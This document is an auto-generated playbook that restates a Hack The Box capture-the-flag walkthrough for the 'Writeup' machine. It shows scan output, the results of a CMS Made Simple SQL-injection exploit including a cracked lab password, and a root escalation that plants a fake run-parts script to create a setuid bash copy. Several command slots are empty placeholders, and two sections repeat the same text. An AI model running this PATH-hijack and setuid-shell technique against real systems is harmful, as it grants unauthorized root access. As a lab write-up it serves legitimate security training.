# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3698C6124910AE2A`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Writeup/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Writeup/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1,Recon Page check Because of Donkey DoS protection, we can not use ffuf or gobuster to enumerate the web-contents. From the robots.txt, we found the hidden web-content /writeup. From the source code, we can find the valid version of the cms CMS Made Simple In this place, we do not know the extract version of this cms so, I would just search the exploits about that CMS Made Simple < 2.2.10 - SQL Injection | php/webapps/46635.py In github, there is a python3 version of exploit script 2, shell as root There is no sudo here, so we can not check sudo -l So we need to check the process in the background, I would upload the pspy64 And there is no absolute path of run-parts, so we can just write our own run-parts in the /usr/local/bin/ or /usr/local/sbin Then just restart the ssh /bin/wither -p , we can get the root shell.

## Concept

1,Recon Page check Because of Donkey DoS protection, we can not use ffuf or gobuster to enumerate the web-contents. From the robots.txt, we found the hidden web-content /writeup. From the source code, we can find the valid version of the cms CMS Made Simple In this place, we do not know the extract version of this cms so, I would just search the exploits about that CMS Made Simple < 2.2.10 - SQL Injection | php/webapps/46635.py In github, there is a python3 version of exploit script 2, shell as root There is no sudo here, so we can not check sudo -l So we need to check the process in the background, I would upload the pspy64 And there is no absolute path of run-parts, so we can just write our own run-parts in the /usr/local/bin/ or /usr/local/sbin Then just restart the ssh /bin/wither -p , we can get the root shell.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, ffuf, python, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.2p1 Debian 2+deb12u1 (protocol 2.0)
| ssh-hostkey: 
|   256 37:2e:14:68:ae:b9:c2:34:2b:6e:d9:92:bc:bf:bd:28 (ECDSA)
|_  256 93:ea:a8:40:42:c1:a8:33:85:b3:56:00:62:1c:a0:ab (ED25519)
80/tcp open  http    Apache httpd 2.4.25 ((Debian))
|_http-server-header: Apache/2.4.25 (Debian)
|_http-title: Nothing here yet.
| http-robots.txt: 1 disallowed entry 
|_/writeup/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** [+] Salt for password found: 5a599ef579066807
[+] Username found: jkr
[+] Email found: jkr@writeup.htb
[+] Password found: 62def4866937f08cc13bab43bb14e6f7
[+] Password cracked: raykayjay9

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
2019/06/17 01:37:09 CMD: UID=0    PID=3253   | sshd: [accepted]
2019/06/17 01:37:09 CMD: UID=0    PID=3254   | sshd: [accepted]  
2019/06/17 01:37:15 CMD: UID=0    PID=3255   | sshd: jkr [priv]  
2019/06/17 01:37:15 CMD: UID=0    PID=3256   | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new 
2019/06/17 01:37:16 CMD: UID=0    PID=3257   | run-parts --lsbsysinit /etc/update-motd.d
2019/06/17 01:37:16 CMD: UID=0    PID=3258   | /bin/sh /etc/update-motd.d/10-uname
2019/06/17 01:37:16 CMD: UID=0    PID=3259   | sshd: jkr [priv]  
2019/06/17 01:37:16 CMD: UID=1000 PID=3260   | -bash 
2019/06/17 01:37:16 CMD: UID=1000 PID=3261   | -bash 
2019/06/17 01:37:16 CMD: UID=1000 PID=3262   | -bash 
2019/06/17 01:37:16 CMD: UID=1000 PID=3263   | -bash 
2019/06/17 01:37:16 CMD: UID=1000 PID=3264   | -bash

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
ls -ld /usr/local/bin/ /usr/local/sbin/
drwx-wsr-x 2 root staff 20480 Apr 19 04:11 /usr/local/bin/
drwx-wsr-x 2 root staff 12288 Apr 19 04:11 /usr/local/sbin/
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
jkr@writeup:~$ echo -e '#!/bin/bash\n\ncp /bin/bash /bin/wither\nchmod u+s /bin/wither' > /usr/local/bin/run-parts; chmod +x /usr/local/bin/run-parts
jkr@writeup:~$ cat /usr/local/bin/run-parts
#!/bin/bash

cp /bin/bash /bin/wither
chmod u+s /bin/wither

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Writeup/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Writeup/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
